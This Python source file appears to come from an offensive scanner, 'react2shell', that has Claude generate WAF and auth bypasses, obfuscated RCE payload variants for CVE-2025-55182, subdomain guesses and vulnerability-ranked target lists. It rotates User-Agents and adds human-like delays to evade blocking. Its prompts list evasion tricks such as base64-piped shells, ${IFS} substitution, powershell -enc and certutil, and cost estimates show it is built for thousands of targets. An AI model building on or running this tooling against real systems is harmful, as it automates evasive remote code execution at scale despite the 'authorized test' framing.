"""
AI Advisor - Intelligent assistance for scanning when static methods fail

Provides:
- WAF bypass suggestions (when static bypasses fail)
- Auth bypass suggestions (when static bypasses fail)
- User-Agent rotation (smart selection based on failures)
- Tech stack detection (when regex is uncertain)
- Subdomain prediction (pattern-based discovery)
- Response caching to reduce API costs

Design: Static methods ALWAYS run first. AI is only called as fallback.
"""

import os
import json
import time
import random
import hashlib
from typing import Optional, Dict, List, Any
from datetime import datetime
from pathlib import Path


class AIAdvisor:
    """
    Single class for all AI assistance.
    Only called when static methods fail - keeps costs low.
    """

    # Realistic browser User-Agents for rotation
    USER_AGENTS = [
        # Chrome on Windows
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
        # Chrome on Mac
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        # Firefox on Windows
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        # Firefox on Mac
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14.2; rv:121.0) Gecko/20100101 Firefox/121.0",
        # Safari on Mac
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
        # Edge on Windows
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
        # Chrome on Linux
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        # Mobile - iPhone
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
        # Mobile - Android
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    ]

    # Human-like delays (seconds)
    HUMAN_DELAYS = {
        'min': 0.5,
        'max': 2.0,
        'after_block': 3.0,  # Longer delay after getting blocked
        'between_ai_calls': 1.0,  # Delay between AI API calls
    }

    def __init__(
        self,
        api_key: Optional[str] = None,
        enabled: bool = True,
        verbose: bool = False,
        model: str = "claude-sonnet-4-20250514",
        enable_cache: bool = True,
        cache_dir: Optional[str] = None
    ):
        """
        Initialize AI Advisor.

        Args:
            api_key: Anthropic API key (or uses ANTHROPIC_API_KEY env var)
            enabled: Whether AI features are enabled
            model: Claude model to use
            enable_cache: Enable response caching to reduce API costs
            cache_dir: Directory for cache files (default: ~/.cache/react2shell/ai)
        """
        self.api_key = api_key or os.environ.get('ANTHROPIC_API_KEY')
        self.enabled = enabled and bool(self.api_key)
        self.verbose = verbose
        self.model = model
        self.client = None

        # Statistics
        self.calls_made = 0
        self.cost_estimate = 0.0
        self.successful_suggestions = 0
        self.cache_hits = 0

        # Track failed user agents per target to avoid reuse
        self._failed_user_agents: Dict[str, List[str]] = {}

        # Cache configuration
        self.enable_cache = enable_cache
        if cache_dir:
            self.cache_dir = Path(cache_dir)
        else:
            self.cache_dir = Path.home() / '.cache' / 'react2shell' / 'ai'

        if self.enable_cache:
            try:
                self.cache_dir.mkdir(parents=True, exist_ok=True)
            except Exception as e:
                if self.verbose:
                    print(f"[AI] Cache disabled: {str(e)[:50]}")
                self.enable_cache = False

        # Initialize client
        if self.enabled:
            try:
                import anthropic
                self.client = anthropic.Anthropic(api_key=self.api_key)
                if self.verbose:
                    cache_status = "enabled" if self.enable_cache else "disabled"
                    print(f"[AI] AI Advisor initialized (cache: {cache_status})")
            except ImportError:
                print("[WARN] anthropic package not installed. Run: pip install anthropic")
                self.enabled = False
                self.client = None
            except Exception as e:
                print(f"[WARN] Failed to initialize AI Advisor: {str(e)[:100]}")
                self.enabled = False
                self.client = None

    def _get_cache_key(self, method: str, *args) -> str:
        """Generate a cache key from method name and arguments."""
        key_data = f"{method}:{json.dumps(args, sort_keys=True, default=str)}"
        return hashlib.md5(key_data.encode()).hexdigest()

    def _get_cached(self, cache_key: str) -> Optional[Any]:
        """Get cached response if available and not expired (24h TTL)."""
        if not self.enable_cache:
            return None

        cache_file = self.cache_dir / f"{cache_key}.json"
        try:
            if cache_file.exists():
                # Check if cache is expired (24 hours)
                mtime = cache_file.stat().st_mtime
                if time.time() - mtime < 86400:  # 24 hours
                    with open(cache_file, 'r') as f:
                        self.cache_hits += 1
                        if self.verbose:
                            print(f"[AI] Cache hit: {cache_key[:8]}...")
                        return json.load(f)
        except Exception:
            pass
        return None

    def _set_cached(self, cache_key: str, data: Any) -> None:
        """Store response in cache."""
        if not self.enable_cache:
            return

        cache_file = self.cache_dir / f"{cache_key}.json"
        try:
            with open(cache_file, 'w') as f:
                json.dump(data, f)
        except Exception:
            pass

    @property
    def is_available(self) -> bool:
        """Check if AI features are available."""
        return self.enabled and self.client is not None

    def human_delay(self, after_block: bool = False) -> None:
        """
        Add human-like delay between requests.

        Args:
            after_block: If True, use longer delay (just got blocked)
        """
        if after_block:
            delay = self.HUMAN_DELAYS['after_block'] + random.uniform(0, 1)
        else:
            delay = random.uniform(self.HUMAN_DELAYS['min'], self.HUMAN_DELAYS['max'])

        time.sleep(delay)

    def get_smart_user_agent(self, target_url: str, failed_agents: Optional[List[str]] = None) -> str:
        """
        Get a User-Agent that hasn't failed for this target.

        Args:
            target_url: The target URL
            failed_agents: List of User-Agents that already failed

        Returns:
            A User-Agent string that hasn't been tried yet
        """
        # Get or initialize failed agents list for this target
        if target_url not in self._failed_user_agents:
            self._failed_user_agents[target_url] = []

        if failed_agents:
            self._failed_user_agents[target_url].extend(failed_agents)

        failed = set(self._failed_user_agents[target_url])

        # Find agents that haven't failed
        available = [ua for ua in self.USER_AGENTS if ua not in failed]

        if available:
            return random.choice(available)
        else:
            # All agents tried, reset and pick random
            self._failed_user_agents[target_url] = []
            return random.choice(self.USER_AGENTS)

    def mark_user_agent_failed(self, target_url: str, user_agent: str) -> None:
        """Mark a User-Agent as failed for a specific target."""
        if target_url not in self._failed_user_agents:
            self._failed_user_agents[target_url] = []
        if user_agent not in self._failed_user_agents[target_url]:
            self._failed_user_agents[target_url].append(user_agent)

    def suggest_bypass(
        self,
        block_type: str,
        target_url: str,
        response_code: int,
        response_body: str,
        response_headers: Dict[str, str],
        failed_attempts: List[str],
        waf_type: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Get AI bypass suggestion when ALL static bypasses have failed.
        Works for BOTH WAF and auth blocks.

        Args:
            block_type: 'waf' or 'auth'
            target_url: The blocked URL
            response_code: HTTP status code (403, 401, etc.)
            response_body: Response body snippet
            response_headers: Response headers
            failed_attempts: List of bypass technique names that failed
            waf_type: Detected WAF type (if known)

        Returns:
            Dict with bypass suggestion or None if AI unavailable
        """
        if not self.is_available:
            return None

        # Check cache (key based on block signature, not URL - allows reuse across targets)
        cache_key = self._get_cache_key(
            "bypass", block_type, response_code, waf_type, sorted(failed_attempts)
        )
        cached = self._get_cached(cache_key)
        if cached:
            return cached

        # Truncate response body for prompt
        body_snippet = response_body[:500] if response_body else "(empty)"

        # Build prompt
        prompt = f"""You are a security researcher testing {block_type.upper()} bypass techniques during an authorized penetration test.

TARGET: {target_url}
BLOCK TYPE: {block_type}
WAF DETECTED: {waf_type or 'Unknown'}

BLOCKED RESPONSE:
- Status Code: {response_code}
- Headers: {json.dumps(dict(list(response_headers.items())[:10]), indent=2)}
- Body snippet: {body_snippet}

STATIC BYPASSES ALREADY TRIED (all failed):
{json.dumps(failed_attempts[:20], indent=2)}

Analyze the blocking pattern and suggest ONE new bypass technique that:
1. Has NOT been tried yet (check the failed list!)
2. Targets the SPECIFIC blocking mechanism shown in the response
3. Uses encoding, header tricks, or path manipulation appropriate for this block

Consider these techniques if not already tried:
- Unicode/UTF-8 encoding variations
- Double URL encoding
- Case mixing (HtTp instead of HTTP)
- Null byte injection (%00)
- Path normalization tricks (..;/, //)
- HTTP method override headers
- IP spoofing headers (X-Forwarded-For: 127.0.0.1)
- Content-Type manipulation
- Chunked transfer encoding

Return ONLY valid JSON (no markdown, no explanation):
{{"technique": "descriptive name", "headers": {{"Header-Name": "value"}}, "path_modification": "prefix or suffix to add to path", "encoding": "type of encoding to apply", "user_agent": "specific UA if needed", "reason": "brief explanation why this might work"}}"""

        try:
            self.human_delay()  # Small delay before API call

            response = self.client.messages.create(
                model=self.model,
                max_tokens=500,
                messages=[{"role": "user", "content": prompt}]
            )

            self.calls_made += 1
            self.cost_estimate += 0.004  # ~$0.004 per call estimate

            # Parse response
            text = response.content[0].text.strip()

            # Handle markdown code blocks
            if text.startswith("```"):
                text = text.split("```")[1]
                if text.startswith("json"):
                    text = text[4:]
                text = text.strip()

            result = json.loads(text)

            if self.verbose:
                print(f"[AI] Bypass suggestion: {result.get('technique', 'unknown')}")

            # Cache successful result
            self._set_cached(cache_key, result)

            return result

        except json.JSONDecodeError as e:
            if self.verbose:
                print(f"[AI] Failed to parse bypass suggestion: {str(e)[:50]}")
            return None
        except Exception as e:
            if self.verbose:
                print(f"[AI] Error getting bypass suggestion: {str(e)[:100]}")
            return None

    def analyze_tech_stack(
        self,
        target_url: str,
        response_headers: Dict[str, str],
        html_snippet: str,
        js_snippet: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Analyze tech stack when regex detection is uncertain.

        Args:
            target_url: Target URL
            response_headers: HTTP response headers
            html_snippet: HTML content snippet
            js_snippet: JavaScript bundle snippet (optional)

        Returns:
            Dict with tech stack analysis or None
        """
        if not self.is_available:
            return None

        # Check cache (keyed by URL)
        cache_key = self._get_cache_key("tech_stack", target_url)
        cached = self._get_cached(cache_key)
        if cached:
            return cached

        prompt = f"""Analyze this HTTP response to identify the technology stack.

TARGET: {target_url}

HEADERS:
{json.dumps(dict(list(response_headers.items())[:15]), indent=2)}

HTML (first 1500 chars):
{html_snippet[:1500] if html_snippet else "(no HTML)"}

JAVASCRIPT (first 1000 chars):
{js_snippet[:1000] if js_snippet else "(no JS analyzed)"}

Identify:
1. React version (look for version strings, __REACT_DEVTOOLS__, react.production.min.js patterns)
2. Meta-framework (Next.js, Remix, Gatsby, Vite, etc.)
3. RSC (React Server Components) indicators ($L, $T, createFromFetch, flight protocol)
4. Server runtime hints
5. Any CVE-2025-55182 vulnerability indicators

Return ONLY valid JSON:
{{"react_version": "x.x.x or null", "framework": "Next.js/Remix/etc or null", "rsc_indicators": ["list of indicators found"], "server_actions": true/false, "vulnerable_indicators": ["list"], "confidence": "high/medium/low", "notes": "brief explanation"}}"""

        try:
            self.human_delay()

            response = self.client.messages.create(
                model=self.model,
                max_tokens=500,
                messages=[{"role": "user", "content": prompt}]
            )

            self.calls_made += 1
            self.cost_estimate += 0.003

            text = response.content[0].text.strip()
            if text.startswith("```"):
                text = text.split("```")[1]
                if text.startswith("json"):
                    text = text[4:]
                text = text.strip()

            result = json.loads(text)

            # Cache successful result
            self._set_cached(cache_key, result)

            return result

        except Exception as e:
            if self.verbose:
                print(f"[AI] Error analyzing tech stack: {str(e)[:100]}")
            return None

    def predict_subdomains(
        self,
        domain: str,
        known_subdomains: List[str]
    ) -> List[str]:
        """
        Predict additional subdomains based on patterns in known subdomains.

        Args:
            domain: Root domain (e.g., "example.com")
            known_subdomains: List of already discovered subdomains

        Returns:
            List of predicted subdomain prefixes to try
        """
        if not self.is_available:
            return []

        # Limit known subs to avoid huge prompts
        known_sample = known_subdomains[:50]

        # Check cache (keyed by domain and known subdomain count range)
        # Use count range to allow some cache reuse as subs are discovered
        sub_count_bucket = (len(known_subdomains) // 10) * 10  # Bucket by 10s
        cache_key = self._get_cache_key("subdomains", domain, sub_count_bucket)
        cached = self._get_cached(cache_key)
        if cached:
            # Filter out any that are now known
            known_prefixes = set()
            for sub in known_subdomains:
                if '.' in sub:
                    prefix = sub.split('.')[0]
                    known_prefixes.add(prefix.lower())
            return [p for p in cached if p.lower() not in known_prefixes]

        prompt = f"""You are helping with authorized subdomain enumeration for a bug bounty program.

DOMAIN: {domain}
KNOWN SUBDOMAINS: {json.dumps(known_sample, indent=2)}

Based on the naming patterns observed, predict 20 additional subdomains that likely exist.

Consider:
- Development patterns (dev, staging, uat, qa, test, sandbox, preprod, demo)
- API patterns (api, api-v1, api-v2, graphql, rest, gateway)
- Admin patterns (admin, dashboard, portal, console, internal, backoffice)
- App patterns (app, web, mobile, m, cdn, assets, static)
- Regional patterns (us, eu, asia, east, west)
- Numbered patterns (if you see app1, predict app2, app3)
- Framework hints (vercel, netlify, next if it's a React/Next.js app)

Return ONLY the subdomain prefixes, one per line, no explanation:
dev
staging
api
..."""

        try:
            self.human_delay()

            response = self.client.messages.create(
                model=self.model,
                max_tokens=500,
                messages=[{"role": "user", "content": prompt}]
            )

            self.calls_made += 1
            self.cost_estimate += 0.002

            text = response.content[0].text.strip()
            predictions = [line.strip() for line in text.split('\n') if line.strip()]

            # Cache raw predictions (before filtering)
            self._set_cached(cache_key, predictions)

            # Filter out any that are already known
            known_prefixes = set()
            for sub in known_subdomains:
                if '.' in sub:
                    prefix = sub.split('.')[0]
                    known_prefixes.add(prefix.lower())

            new_predictions = [p for p in predictions if p.lower() not in known_prefixes]

            if self.verbose:
                print(f"[AI] Predicted {len(new_predictions)} new subdomains")

            return new_predictions[:20]  # Limit to 20

        except Exception as e:
            if self.verbose:
                print(f"[AI] Error predicting subdomains: {str(e)[:100]}")
            return []

    def suggest_rce_payload(
        self,
        target_url: str,
        os_type: str,
        failed_payloads: List[str],
        response_code: int,
        response_body: str,
        response_headers: Dict[str, str],
        waf_type: Optional[str] = None,
        callback_url: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Generate AI-powered RCE payload variants when standard payloads fail.

        Args:
            target_url: Target URL
            os_type: 'linux' or 'windows'
            failed_payloads: List of payload names that failed
            response_code: HTTP status code from failed attempt
            response_body: Response body snippet
            response_headers: Response headers
            waf_type: Detected WAF type (if known)
            callback_url: Callback URL for verification (optional)

        Returns:
            Dict with payload suggestion or None
        """
        if not self.is_available:
            return None

        # Check cache
        cache_key = self._get_cache_key(
            "rce_payload", os_type, response_code, waf_type, sorted(failed_payloads)
        )
        cached = self._get_cached(cache_key)
        if cached:
            return cached

        body_snippet = response_body[:500] if response_body else "(empty)"

        prompt = f"""You are a security researcher testing RCE payloads for CVE-2025-55182 (React Server Components vulnerability) during an authorized penetration test.

TARGET: {target_url}
OS TYPE: {os_type}
WAF DETECTED: {waf_type or 'Unknown'}
CALLBACK URL: {callback_url or 'None (use echo output)'}

BLOCKED RESPONSE:
- Status Code: {response_code}
- Headers: {json.dumps(dict(list(response_headers.items())[:10]), indent=2)}
- Body snippet: {body_snippet}

PAYLOADS ALREADY TRIED (all failed):
{json.dumps(failed_payloads, indent=2)}

The vulnerability is in React Server Components - payloads are sent via multipart form data to RSC endpoints.
The standard payload executes: echo $((41*271)) which should output 11111

Generate ONE new RCE payload variant that:
1. Has NOT been tried yet
2. Evades the specific blocking pattern shown
3. Still achieves command execution on {os_type}
4. Uses encoding/obfuscation appropriate for this WAF

Consider these evasion techniques:
- Base64 encoding: echo payload | base64 -d | sh
- Hex encoding: echo -e "\\x73\\x68"
- Variable substitution: ${{IFS}} instead of spaces
- Command substitution variants: `cmd` vs $(cmd)
- Null bytes or newlines to break signatures
- Unicode/UTF-8 tricks
- Alternative shells: /bin/bash, /bin/dash, busybox
- For Windows: powershell -enc, cmd /c, certutil tricks

Return ONLY valid JSON (no markdown):
{{"payload_name": "descriptive_name", "shell_command": "the actual command to execute", "encoding": "type of encoding used", "multipart_boundary": "custom boundary if needed", "content_type": "custom content-type if needed", "headers": {{"extra": "headers"}}, "reason": "why this might evade the WAF"}}"""

        try:
            self.human_delay()

            response = self.client.messages.create(
                model=self.model,
                max_tokens=800,
                messages=[{"role": "user", "content": prompt}]
            )

            self.calls_made += 1
            self.cost_estimate += 0.005  # Slightly higher for longer prompt

            text = response.content[0].text.strip()
            if text.startswith("```"):
                text = text.split("```")[1]
                if text.startswith("json"):
                    text = text[4:]
                text = text.strip()

            result = json.loads(text)

            if self.verbose:
                print(f"[AI] RCE payload suggestion: {result.get('payload_name', 'unknown')}")

            # Cache successful result
            self._set_cached(cache_key, result)

            return result

        except json.JSONDecodeError as e:
            if self.verbose:
                print(f"[AI] Failed to parse RCE payload suggestion: {str(e)[:50]}")
            return None
        except Exception as e:
            if self.verbose:
                print(f"[AI] Error getting RCE payload suggestion: {str(e)[:100]}")
            return None

    def prioritize_targets(
        self,
        targets: List[str],
        program_context: Optional[str] = None,
        batch_size: int = 50
    ) -> List[Dict[str, Any]]:
        """
        Rank targets by vulnerability likelihood using AI analysis.

        Args:
            targets: List of target URLs to prioritize
            program_context: Optional context about the bug bounty program
            batch_size: Number of targets to process per AI call

        Returns:
            List of dicts with 'url', 'priority' (1-10), and 'reason'
        """
        if not self.enabled or not self.client:
            # Return original order with default priority
            return [{'url': url, 'priority': 5, 'reason': 'AI disabled'} for url in targets]

        if len(targets) <= 3:
            # Not worth AI call for tiny lists
            return [{'url': url, 'priority': 5, 'reason': 'Small target list'} for url in targets]

        # Cache key based on target list hash
        targets_hash = hashlib.md5('|'.join(sorted(targets[:100])).encode()).hexdigest()[:16]
        cache_key = self._get_cache_key('prioritize', targets_hash)

        cached = self._get_cached(cache_key)
        if cached:
            if self.verbose:
                print(f"[AI] Cache hit for target prioritization")
            return cached

        all_prioritized = []

        # Process in batches
        for i in range(0, len(targets), batch_size):
            batch = targets[i:i + batch_size]

            prompt = f"""Analyze these target URLs and rank them by likelihood of having React Server Components (RSC) vulnerability (CVE-2025-55182).

Score each URL from 1-10:
- 10: Very likely vulnerable (React/Next.js indicators in URL, modern tech stack patterns)
- 7-9: Likely (SaaS, modern web apps, tech companies)
- 4-6: Possible (generic web apps, unknown stack)
- 1-3: Unlikely (static sites, legacy patterns, non-React indicators)

Consider:
1. URL patterns suggesting React/Next.js (_next, /api, /app, vercel domains)
2. Company/domain type (SaaS more likely than legacy enterprise)
3. Technology indicators in subdomains (app., dashboard., portal.)
4. Known hosting patterns (Vercel, Netlify = higher React likelihood)

{f"Program context: {program_context}" if program_context else ""}

TARGET URLS (batch {i//batch_size + 1}):
{chr(10).join(batch)}

Return JSON array with each target:
[
  {{"url": "https://example.com", "priority": 8, "reason": "Next.js indicators in URL structure"}},
  ...
]

Only return the JSON array, no other text."""

            try:
                self.calls_made += 1
                self.cost_estimate += 0.004  # Estimate per call

                response = self.client.messages.create(
                    model=self.model,
                    max_tokens=2000,
                    messages=[
                        {"role": "user", "content": prompt}
                    ]
                )

                text = response.content[0].text.strip()
                if text.startswith("```"):
                    text = text.split("```")[1]
                    if text.startswith("json"):
                        text = text[4:]
                    text = text.strip()

                batch_results = json.loads(text)
                all_prioritized.extend(batch_results)

                if self.verbose:
                    high_priority = len([r for r in batch_results if r.get('priority', 0) >= 7])
                    print(f"[AI] Prioritized batch {i//batch_size + 1}: {high_priority} high priority targets")

                # Small delay between batches
                if i + batch_size < len(targets):
                    time.sleep(self.HUMAN_DELAYS['between_ai_calls'])

            except json.JSONDecodeError:
                # Fall back to default for this batch
                all_prioritized.extend([{'url': url, 'priority': 5, 'reason': 'Parse error'} for url in batch])
            except Exception as e:
                if self.verbose:
                    print(f"[AI] Error prioritizing batch: {str(e)[:100]}")
                all_prioritized.extend([{'url': url, 'priority': 5, 'reason': 'API error'} for url in batch])

        # Sort by priority (descending)
        all_prioritized.sort(key=lambda x: x.get('priority', 0), reverse=True)

        # Cache results
        self._set_cached(cache_key, all_prioritized)

        return all_prioritized

    def get_stats(self) -> Dict[str, Any]:
        """Get AI advisor statistics."""
        return {
            "enabled": self.enabled,
            "api_calls": self.calls_made,
            "cache_hits": self.cache_hits,
            "estimated_cost": f"${self.cost_estimate:.3f}",
            "successful_suggestions": self.successful_suggestions,
            "cache_enabled": self.enable_cache,
        }

    def log_success(self) -> None:
        """Log a successful AI suggestion (bypass worked, etc.)"""
        self.successful_suggestions += 1


class ScanMode:
    """Scan mode configuration."""

    FAST = "fast"
    SMART = "smart"
    THOROUGH = "thorough"

    @staticmethod
    def get_config(mode: str) -> Dict[str, Any]:
        """
        Get configuration for a scan mode.

        Args:
            mode: 'fast', 'smart', or 'thorough'

        Returns:
            Dict with mode configuration
        """
        configs = {
            "fast": {
                "ai_bypass": False,
                "ai_tech_detect": False,
                "ai_subdomain_predict": False,
                "ai_rce_mutation": False,
                "ai_target_prioritize": False,
                "ai_all_tech": False,
                "description": "Static bypasses only, no AI (free)",
            },
            "smart": {
                "ai_bypass": True,  # AI when static fails
                "ai_tech_detect": True,  # AI when regex uncertain
                "ai_subdomain_predict": False,
                "ai_rce_mutation": True,  # AI RCE payload variants when blocked
                "ai_target_prioritize": False,  # Only in thorough mode
                "ai_all_tech": False,
                "description": "Static first, AI fallback (~$1/1k targets)",
            },
            "thorough": {
                "ai_bypass": True,
                "ai_tech_detect": True,
                "ai_subdomain_predict": True,
                "ai_rce_mutation": True,
                "ai_target_prioritize": True,  # AI prioritizes targets
                "ai_all_tech": True,  # AI for all tech detection
                "description": "Full AI assistance (~$5-10/1k targets)",
            },
        }

        return configs.get(mode, configs["fast"])

    @staticmethod
    def print_mode_info(mode: str) -> None:
        """Print information about the selected mode."""
        config = ScanMode.get_config(mode)

        mode_display = {
            "fast": "\033[92m--fast\033[0m",      # Green
            "smart": "\033[93m--smart\033[0m",    # Yellow
            "thorough": "\033[91m--thorough\033[0m",  # Red
        }

        print(f"\n[*] Scan Mode: {mode_display.get(mode, mode)}")
        print(f"    {config['description']}")

        features = []
        if config['ai_bypass']:
            features.append("AI Bypass")
        if config['ai_rce_mutation']:
            features.append("AI RCE Mutation")
        if config['ai_tech_detect']:
            features.append("AI Tech Detect")
        if config['ai_subdomain_predict']:
            features.append("AI Subdomain Predict")

        if features:
            print(f"    AI Features: {', '.join(features)}")
        else:
            print(f"    AI Features: None (static only)")
